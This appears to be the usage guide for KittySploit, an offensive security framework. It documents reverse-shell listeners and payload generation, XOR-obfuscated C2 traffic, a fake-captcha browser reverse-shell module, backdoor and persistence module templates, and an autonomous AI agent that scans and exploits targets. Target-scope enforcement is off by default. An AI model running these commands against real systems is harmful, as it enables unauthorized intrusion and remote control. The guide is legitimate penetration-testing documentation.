# KittySploit — Detailed Usage

This guide covers day-to-day usage of the KittySploit framework. For installation, see [README.md](README.md). For the extension registry and catalog, see [kittysploit.com](https://kittysploit.com).

**In this guide:** [Marketplace](#marketplace) · [Agent](#autonomous-agent) · [KittyProxy](#kittyproxy)

---

## Table of Contents

1. [Getting Started](#getting-started)
2. [Console Basics](#console-basics)
3. [Workspaces & Scope](#workspaces-scope)
4. [Autonomous Agent](#autonomous-agent)
5. [Scanner & Workflows](#scanner-workflows)
6. [Manual Exploitation](#manual-exploitation)
7. [KittyProxy](#kittyproxy)
8. [KittyMission](#kittymission)
9. [Marketplace](#marketplace)
10. [Collaboration & Automation](#collaboration-automation)
11. [Environment Variables](#environment-variables)
12. [Example Cookbooks](#example-cookbooks)

---

## Getting Started

### Start the console

```bash
python3 kittyconsole.py          # direct
./start_kittysploit.sh           # after install
kittysploit                      # if pip-installed
```

### Startup options

| Flag | Description |
|------|-------------|
| `-q`, `--quiet` | Start without banner |
| `-m MODULE`, `-o "k=v,..."`, `-e` | Run one module non-interactively and exit |
| `--proxy` | Start integrated proxy with interactive CLI |
| `--proxy-host`, `--proxy-port`, `--proxy-mode http\|socks` | Proxy bind settings |
| `-r`, `--rpc` / `-a`, `--api` | Start RPC (8888) or API (5000) server |
| `--api-key` or `KITTYSPLOIT_API_KEY` | Required for RPC/API |
| `--telegram` | Headless: Telegram bot only (keeps process alive) |
| `--telegram-chat-id`, `--telegram-token`, `--telegram-dangerous-consent` | Telegram headless options |
| `-v`, `--version` | Print version |

### One-shot commands (no interactive prompt)

```bash
kittysploit agent target.com --llm-local --llm-model llama3.1:8b
kittysploit scanner -u https://example.com
```

### Non-interactive module execution

```bash
python3 kittyconsole.py -m auxiliary/scanner/http/dir_bruteforce \
  -o "target=example.com,port=443,ssl=true" -e
```

### First launch

On first run, the framework prompts for **charter acceptance** and database encryption setup. Use `doctor` inside the console to verify your environment.

```bash
kittysploit> doctor
kittysploit> agent doctor
```

### Getting help

```bash
help                    # list all commands
help agent              # help for a specific command
tuto                    # module-type tutorials
tuto exploits           # step-by-step for exploits, listeners, etc.
```

---

## Console Basics

The prompt shows your workspace, active sessions, and loaded module:

```
kittysploit (exploits/multi/http/...)>
```

### Module workflow (Metasploit-like)

```bash
search wordpress --type exploits --protocol http
use exploits/multi/http/some_cve
show options
show info
set rhost 192.168.1.100
set rport 443
set ssl true
check                   # if the module supports it
run
back
```

### Module discovery

```bash
show exploits
show auxiliary
show payloads
show listeners
search --cve CVE-2026-24849
sync now                # refresh module index
```

---

## Workspaces & Scope

Organize engagement data per client or assessment:

```bash
workspace list
workspace create client-2026 -d "ACME engagement"
workspace switch client-2026
workspace stats

host --add 10.0.0.15
host --list
vuln --list

scope status                    # default: enforcement **off** → any target OK
scope disable                   # same as default (no allowlist checks)
scope open                      # lab: enforcement **on** but allow-all (0.0.0.0/0 + *)
scope enable
scope allow ip 10.0.0.0/24
scope allow domain *.client.example
scope rate 30 60
scope check 10.0.0.15

campaign                # attack graph from workspace data
campaign --preview
```

---

## Autonomous Agent

The agent runs a full scan → analyze → reason → exploit → report pipeline.

### Basic usage

```bash
agent target.com
agent https://target.com --threads 10 --safety-profile discreet
agent target.com --no-exploit --goal recon
agent target.com --plan-only --dry-run
```

### Local LLM (Ollama)

```bash
agent target.com --llm-local --llm-model llama3.1:8b
agent target.com --llm-local --llm-endpoint http://127.0.0.1:11434/api/chat
```

### Safety profiles & goals

```bash
agent target.com --goal obtain-shell --approve-risk intrusive
agent target.com --shell-hunter --approve-risk intrusive
agent target.com --profile safe-web --dry-run
agent target.com --profile internal-lab --approve-risk intrusive
```

Risk levels (low → high): `read` → `active` → `intrusive` → `destructive`. Approving a higher level includes lower levels.

### Proxy-aware agent

```bash
proxy start --host 127.0.0.1 --port 8080
# browse the target through the proxy, then:
agent https://target.com --reuse-proxy-auth --http-replay active --approve-active-replay
```

### Resume & diagnostics

```bash
agent --resume agent_20260618T120000_ab12cd34ef
agent doctor
agent doctor --json
agent explain <run_id>
agent replay <run_id>
agent retest <finding_id>
agent profiles
agent metadata
```

---

## Scanner & Workflows

### Bulk scanner

Runs all matching scanner modules against a target:

```bash
scanner -u https://example.com
scanner -u http://192.168.1.100 --threads 24
scanner -u example.com --protocol http --tags ssh
scanner -u example.com --module http/apache_version_check
scanner --list
scanner -u https://example.com --auto-exploit
```

### Declarative workflows

25 bundled workflows are available in `core/workflows/library/`:

`web-recon`, `osint-deep-recon`, `osint-passive-recon`, `service-discovery`, `network-services`, `owasp-quick`, `api-audit`, `client-retest`, `bug-bounty-safe`, `cloud-exposure`, `ad-enum-safe`, `dvwa-lab`, and more.

```bash
workflows list
workflows show web-recon
workflows run web-recon --target example.com --dry-run
workflows run osint-deep-recon -t acme.com --persona_name "Jane Doe"
workflows run owasp-quick -t https://lab.local --set port=8443 --set ssl=true
workflows run client-retest --from-workspace

# Equivalent module path:
use workflow/web-recon
set target example.com
run
```

---

## Manual Exploitation

### Classic reverse shell

```bash
use listeners/multi/reverse_tcp
set lhost 192.168.1.50
set lport 4444
run --background

use exploits/...
set rhost target
set payload payloads/singles/cmd/unix/bash_reverse_tcp
set lhost 192.168.1.50
set lport 4444
run

sessions list
sessions interact <id>
```

### Tailnet lab mesh (KittyNet extension)

Passive inventory of Tailscale peers, optional **KittyNet** mission scope (local overlay or SaaS API), and a visual board.

```bash
tailnet                          # status + suggested LHOST
tailnet peers --online --scope
tailnet mission create internal-lab --tags tag:lab
tailnet import --assets --rhosts --online
tailnet board --open             # HTML dashboard under ~/.kittysploit/tailnet/reports/
tailnet board --demo --open      # illustrative lab without Tailscale installed
doctor --only tailnet

use auxiliary/admin/networking/tailnet_peer_inventory
set demo false
set scope_only true
run
```

KittyNet / KittyRelay Cloud keys come from your **KittySploit platform account** (subscription), then `tailnet kittynet configure --api-key kn_live_…`.

### KittyMesh (KittyRelay listener)

NAT-friendly operator listener over **kittyrelay** (self-host) or **KittyRelay Cloud** (KittySploit platform subscription, from ~€2/mo lab tier).

```bash
# Terminal A — rendezvous hub (no framework)
kittyrelay --host 0.0.0.0 --port 9000

# KittySploit
use listeners/multi/kitty_mesh
set relay_host 127.0.0.1
set relay_port 9000
run
# Copy the printed ks1… token OOB

use payloads/singles/cmd/unix/python_kitty_mesh
set mesh_token ks1....
generate

doctor --only kittymesh
```

Set `use_saas true` on listener/payload when `tailnet kittynet configure` is done and KittyRelay Cloud is live.

**KittyRelay Cloud (local stack dev):** run `python -m services.kittyrelay_cloud`; provision tenants via **KittySploit platform** API (`services/kittyrelay_cloud/PLATFORM.md`). CLI `manage create-tenant` only simulates platform for offline dev.

```bash
tailnet kittynet configure --api-key kn_live_…   # from platform account
set use_saas true                                # on kitty_mesh listener
```

### Payload generation

```bash
use payloads/singles/cmd/unix/python_meterpreter_reverse_tcp
set lhost 10.0.0.5
set lport 4444
generate --format python --output shell.py
generate --encoder xor --iterations 3
compatible_payloads        # when an exploit is loaded
```

### Transforms (C2 stream obfuscation)

Listener and payload **must** use the same transform and key:

```bash
use listeners/multi/reverse_tcp
set transform transforms/python/stream/xor
set key mykey
set lhost 192.168.1.50
set lport 4444
run --background
```

See `tuto transforms` for the full walkthrough.

### Post-exploitation

```bash
sessions interact 1
use post/shell/linux/gather/enum_users
set session 1
run
```

The following read-only audit modules use the same `use`, `set session`, and `run` sequence.

| Module | What it reviews |
| --- | --- |
| `post/shell/macos/gather/security_posture` | FileVault, Gatekeeper, SIP, MDM enrollment, and the local automatic update-check preference. Missing or unrecognized responses appear as unknown. |
| `post/aws/gather/cloudtrail_logging_audit` | Trails visible in the selected region, their destinations, validation, current logging, and reported delivery errors. Requires AWS CLI v2 and the `cloudtrail:DescribeTrails` and `cloudtrail:GetTrailStatus` permissions. |
| `post/azure/gather/activity_log_export_audit` | Configured subscription-level export categories and destinations. Uses the existing Azure SDK credential chain with access to read diagnostic settings on the session's subscription. |

For an open Linux or Windows session, including WinRM:

| Module | Options and output |
| --- | --- |
| `post/shell/multi/gather/listener_owners` | Set `port`, `pid`, or `protocol` to filter local TCP listeners and UDP endpoints. Reports the PID, process, executable path, and associated service when visible to the session. |
| `post/shell/multi/gather/service_triage` | Set `service` to a systemd unit or the exact Windows service name. `minutes` and `max_events` control the recent journal or Service Control Manager events returned with the current state. |
| `post/shell/multi/gather/host_inventory_delta` | Run once to capture a local JSON file. Set `baseline` to that file and run again on the same host to compare processes, services, and listeners. `output` optionally saves the current snapshot to a new file. |

Linux collection uses `ps`, `ss`, and systemd where available. Windows collection uses PowerShell and the session's current permissions. Missing inventory sections are excluded from comparisons.

### Browser exploitation

```bash
browser_server start
browser_server inject
use post/browser/exploit/misc/fake_captcha_reverse_shell
run
sessions list
```

### Sessions & jobs

```bash
sessions list
sessions interact <id>
sessions kill <id>
jobs --list
jobs --kill <id>
route                       # pivot routing
```

---

## KittyProxy

### Inside the console

```bash
proxy start --host 127.0.0.1 --port 8080
proxy status
proxy interactive --auto-start
proxy stop
```

### At startup

```bash
python3 kittyconsole.py --proxy --proxy-port 8080
```

Configure your browser or system to use `http://127.0.0.1:8080`. The [KittyProxy extension](https://github.com/SIA-IOTechnology/KittyProxy) adds a web UI for traffic analysis.

**KittyBrowser lab** (headed Chromium via Playwright, proxy auto-wired):

```bash
browser_lab open https://lab.local
proxy browse https://lab.local
browser_lab bundle export --label capture-1
```

See [docs/kittybrowser.md](docs/kittybrowser.md).

The agent can reuse captured flows with `--reuse-proxy-auth` and `--proxy-flow-limit N`.

---

## KittyMission

Multi-agent mission board (extension UI): fleet of `agent` runs, JSON exploration/coverage, operator approvals.

```bash
python launch_kittymission.py          # http://127.0.0.1:8791
kittysploit> agent board               # URL + fleet summary
kittysploit> agent board --open        # open browser
market install ./apps/KittyMission     # marketplace layout
```

From the board you can start/resume missions, answer flow barriers, approve intrusive risk (persisted in `engagement_graph`), and open per-run exploration + frontier files under `~/.kittysploit/agent/<workspace>/runs/<run_id>/`.

New missions default to profile **`bug-bounty`** (OWASP parallel under bug-bounty-safe catalog). For GraphQL targets use `graphql-audit`; for REST JSON APIs use `api-security` (`agent profiles` lists all presets).

### Mission Replay

Run `python -m core.mission_board.replay` to open the offline replay with a three-event demo. Import the KittyMission **Export audit trail** file (`events.jsonl`) and the KittyProxy **Export JSON** capture from the same mission to see their events on one timeline. Audit timestamps without a time zone are interpreted in the browser's local time zone. The map shows HTTP services observed up to the selected event. Select an HTTP event to inspect its captured metadata. Imports stay in the browser, and playback never sends captured requests.

### Kubernetes Segmentation

Run `python -m core.mission_board.segmentation` and click **Remove virtually** in the demo. Two connections change from **Allowed** to **Blocked**. **Restore rule** returns to the original snapshot.

For your own cluster, run `post/kubernetes/gather/network_policy_snapshot` with an authorized Kubernetes session. The session needs read-only, cluster-wide list permissions for namespaces, pods, and NetworkPolicies. Import `network-policy-snapshot.json` in the viewer, then choose a source pod, protocol, destination port, and rule. Click a destination to see the ingress and egress decisions.

The viewer estimates new pod-to-pod connections under standard NetworkPolicy semantics. It handles label selectors and destination ports, keeps policies selected when you remove a rule, and marks ambiguous IP block and host-network cases as indeterminate. It does not evaluate Services, NAT, vendor-specific policies, or cluster enforcement. The viewer stays offline.

---

## Marketplace

The marketplace distributes two kinds of artifacts:

| Type | Examples | After install |
|------|----------|---------------|
| **Module** | exploits, auxiliary, scanners, payloads | `use exploits/<name>` then `run` |
| **Extension** | UI tools (KittyProxy, KittyOsint, KittyCosmic, KittyCollab, KittyMission, …) | `market launch <id>` or a generated launcher script |

### Browse & search

```bash
market list
market search proxy
market info example-http-exploit
market installed
```

### Account (required to install)

Installation and updates require a marketplace account (`market register` / `market login`). The account is your identity on the registry: purchases of paid exploits or extensions are **linked to it**, not to a single machine.

Once you have bought an item with `market buy <id>`, it stays on your account. You can reinstall it later with `market install <id>` on the same setup or another one after `market login` — **no need to pay again**. The catalog shows owned items as `OWNED` in `market list` / `market info`.

```bash
market register
market login
market buy <id>              # one-time purchase (exploit or extension)
market install <id>          # free if already owned, or if the item is free
```

### Install modules

Modules are installed as stubs under `modules/` and loaded with `use`:

```bash
market install example-http-exploit
market install my-scanner
market install --all-free
market install github:owner/repo
market install /path/to/local/extension   # local folder with extension.toml
```

After installation:

```bash
sync now
use exploits/example_http
show options
run
```

Real module code lives in `extensions/<id>/latest/`; the stub in `modules/` loads it dynamically.

### Install extensions (UI / interface)

UI extensions (web panels, debuggers, protocol analyzers) install into `extensions/<id>/latest/` and generate a launcher at the project root:

```bash
market search "web ui"
market install example-web-ui
market install kittyproxy          # e.g. KittyProxy traffic analysis UI
```

What happens on install:

1. Files are downloaded to `extensions/<id>/latest/`
2. A launcher script is created, e.g. `launch_example_web_ui.py`
3. Configuration may live in `extensions/<id>/latest/config.json`

### Launch extensions

From the console (background job):

```bash
market launch                      # list launchable extensions
market launch example-web-ui
market launch --stop example-web-ui
market launch --foreground example-web-ui
```

Or directly via the generated launcher:

```bash
python launch_example_web_ui.py
./launch_example_web_ui.py
```

### Update & uninstall

```bash
market update                      # all installed items
market update example-web-ui
market uninstall example-http-exploit
market uninstall example-web-ui    # removes extensions/<id>/ and the launcher
market uninstall --all
```

### Publish your own modules & extensions

Create a ready-to-edit marketplace module project directly from the console:

```bash
market create my-new-tool
market create my-exploit --type exploit --author "Jane Doe"
market create my-dashboard --type ui
market create linux-persist --type backdoor
market create chrome-helper --type browser_exploit
market status
market logout
market publish apps/my-new-tool --dry-run
market publish apps/my-new-tool
market mine
market versions my-new-tool
market remove my-new-tool --version 0.1.0
```

Run `market create` without arguments to open the interactive creation wizard.
By default, the project is created in `./apps/<id>/` with `extension.toml`,
`README.md`, a source entry point (`src/module.py`, or `src/main.py` for UI),
and `tests/test_module.py`. Use `--output` to select another parent directory
and `market create --help` for all template, compatibility, permission, and
pricing options. Available categories include `scanner`, `analysis`, `auxiliary`,
`backdoor`, `browser_auxiliary`, `browser_exploit`, `encoder`, `exploit`,
`listener`, `payload`, `post`, `shortcut`, `transform`, `workflow`, and `ui`.
The display name is derived from the module ID unless you pass `--name`.
Use `market status` to check the configured server and whether your saved
marketplace credentials are still accepted. Use `market logout` to remove saved
local credentials without deleting your marketplace account.
Use `market publish <path> --dry-run` to validate and package locally before
uploading. Real publishing requires `market login` and a registry server with a
publish endpoint. To publish an update, increment `version` in `extension.toml`
and run `market publish <path>` again. Use `market mine` to list your published
modules, `market versions <id>` to inspect releases, and `market remove <id>` to
unpublish a module or `market remove <id> --version <version>` to remove one
release.

You can also use the example templates in this repository:

- [Example exploit module](examples/marketplace_modules/example_exploit/README.md) — manifest, stub layout, `use` / `run` workflow
- [Example UI extension](examples/marketplace_modules/example_interface/README.md) — launcher, `extension.toml`, web UI structure

Paid publishing and sales require a Pro account on [kittysploit.com](https://kittysploit.com).

---

## Collaboration & Automation

### Real-time collaboration

```bash
collab_server --host 0.0.0.0 -p 8080 -P secretpass -w team1
collab_connect 192.168.1.10 --port 8080 -P secretpass -u alice -w team1
collab_chat
collab_share_module
collab_sync_module
```

KittyCollab web UI (marketplace extension):

```bash
market install kittycollab    # or: market install ./apps/kittycollab
python launch_kittycollab.py -H 0.0.0.0 -p 5005
# or: market launch kittycollab
```

### Metasploit integration

```bash
msf on
msf on --path /opt/metasploit-framework/bin/msfconsole
msf status
msf off
# Prompt becomes kittysploit:msf — use/show/set/run route to MSF
```

### Tor routing

```bash
tor check
tor enable --socks-port 9050
tor status
tor disable
```

### API / RPC servers

```bash
python3 kittyconsole.py -a --api-port 5000 --api-key "$KITTYSPLOIT_API_KEY"
python3 kittyconsole.py -r --rpc-port 8888 --api-key "$KITTYSPLOIT_API_KEY"
```

### Mobile pairing

From the interactive console, start the restricted mobile API and display a
single-use QR code:

```text
mobile pair
mobile pair --advertise-host 192.168.1.42 --port 5000
mobile status
mobile revoke <device-id>
```

`mobile pair` uses HTTPS by default, generates a local certificate, and embeds
its SHA-256 fingerprint in the QR for certificate pinning. The QR expires after
120 seconds and can only be claimed once. The issued mobile identity has the
`viewer` role: it can read modules, sessions, events and workspace information,
but cannot run modules or mutate the engagement. Use `--insecure-http` only on a
trusted isolated network.

The app claims the QR code with `POST /api/mobile/pair/claim` and JSON fields
`code` and `device_name`. Access tokens last 15 minutes and rotate through a
refresh token valid for 30 days. Pairings and tokens are intentionally held in
memory and are revoked when the framework exits.

### MCP (Cursor / IDE integration)

```bash
python3 kittymcp_server.py --transport stdio --accept-charter
kittymcp-client "scan example.com"
```

### Telegram (remote control)

Configure `~/.kittysploit/telegram.toml` (or run `telegram config` in the console):

```toml
[telegram]
bot_token = "123456:ABC..."
allowed_chat_ids = [123456789]
dangerous_consent = false
```

**Interactive console** (listeners, sessions, and modules stay in the same process):

```text
telegram start
telegram start --chat-id 123456789 --dangerous-consent
telegram status
telegram stop
```

From Telegram: `/menu`, `/sessions` → **Open shell chat** (messages = session commands; quick buttons); `/unfocus`; bottom bar Menu/Sessions/Status.

**Panels:** `/menu`, `/services` — inline control for `browser_server`, `proxy`, `mcp`, `tor`, module shortcuts, listen.

**Viewer** (default): status panels, `browser_server status`, search, show, use, set.

**Operator** (`telegram start --role operator`): start/stop services, `run`, `/listen <port>`, `/exec`, `/kill`.

**Headless** (no CLI prompt — good inside tmux/systemd):

```bash
python3 kittyconsole.py -q --telegram --telegram-chat-id 123456789
```

**Keep running after SSH disconnect** — the SSH session is not the framework; detach the *host process*:

```bash
tmux new -s kitty
cd Kittysploit-framework
python3 kittyconsole.py -q --telegram    # or: python3 kittyconsole.py then telegram start
# Ctrl+B then D to detach — Telegram keeps polling
tmux attach -t kitty
```

Alternatives: `screen -S kitty`, `nohup python3 kittyconsole.py -q --telegram >> ~/.kittysploit/telegram.log 2>&1 &`, or a `systemd` user service.

Only targets you own or are explicitly authorized to test. Restrict `allowed_chat_ids`; enable `dangerous_consent` only when you need `/cmd run` remotely.

### Docker lab environments

```bash
use docker_environments/<name>
run
environments list
environments stop dvwa
lab
```

---

## Environment Variables

| Variable | Use |
|----------|-----|
| `KITTYSPLOIT_API_KEY` | API/RPC authentication |
| `KITTYSPLOIT_MASTER_KEY` | Unlock encrypted database |
| `KITTYSPLOIT_HOME` | Framework root override |
| `KITTYSPLOIT_CONFIG` | Config file path |
| `KITTYSPLOIT_DB_PATH` | Database location |
| `KITTYSPLOIT_MCP_ACCEPT_CHARTER` | Non-interactive charter acceptance |
| `KITTYMCP_OLLAMA_*` | MCP Ollama settings |
| `KITTYSPLOIT_NO_COLOR` | Disable colored output |
| `KITTYSPLOIT_TELEGRAM_BOT_TOKEN` | Telegram bot token |
| `KITTYSPLOIT_TELEGRAM_ALLOWED_CHAT_IDS` | Comma-separated authorized chat IDs |
| `KITTYSPLOIT_TELEGRAM_DANGEROUS_CONSENT` | Allow risky commands from Telegram |
| `KITTYSPLOIT_SCOPE_OPEN` | On startup: apply `scope open` (allow-all allowlist with audit) |

User data is stored under `~/.kittysploit/` (history, TLS certs, agent runs, etc.).

---

## Example Cookbooks

### A. Quick web recon

```bash
kittysploit
workflows run web-recon --target example.com
```

### B. AI-assisted assessment

```bash
kittysploit agent https://target.com --llm-local --safety-profile discreet --goal recon
```

### C. Manual exploit with listener

```bash
kittysploit
use listeners/multi/reverse_tcp && set lhost 10.0.0.5 && set lport 4444 && run --background
search --cve CVE-2026-XXXX --type exploits
use exploits/...
set rhost target.example.com
check && run
sessions interact 1
```

### D. Proxy → agent chain

```bash
kittysploit --proxy --proxy-port 8080
# configure browser proxy, browse the application
agent https://app.local --reuse-proxy-auth
```

### E. Marketplace module

```bash
market search wordpress
market install my-module
sync now
use exploits/my-module
show options && run
```

### F. Marketplace extension (UI)

```bash
market search "web ui"
market install example-web-ui
market launch example-web-ui
# or: python launch_example_web_ui.py
market launch --stop example-web-ui
```

---

## Further Reading

| Resource | Content |
|----------|---------|
| [README.md](README.md) | Install, quick start, feature overview |
| [kittysploit.com](https://kittysploit.com) | Marketplace catalog, Pro publishing |
| [Example exploit module](examples/marketplace_modules/example_exploit/README.md) | Marketplace module template |
| [Example UI extension](examples/marketplace_modules/example_interface/README.md) | Marketplace extension template |
| `help <command>` | In-console reference for every command |
| `tuto <type>` | Step-by-step tutorials per module type |
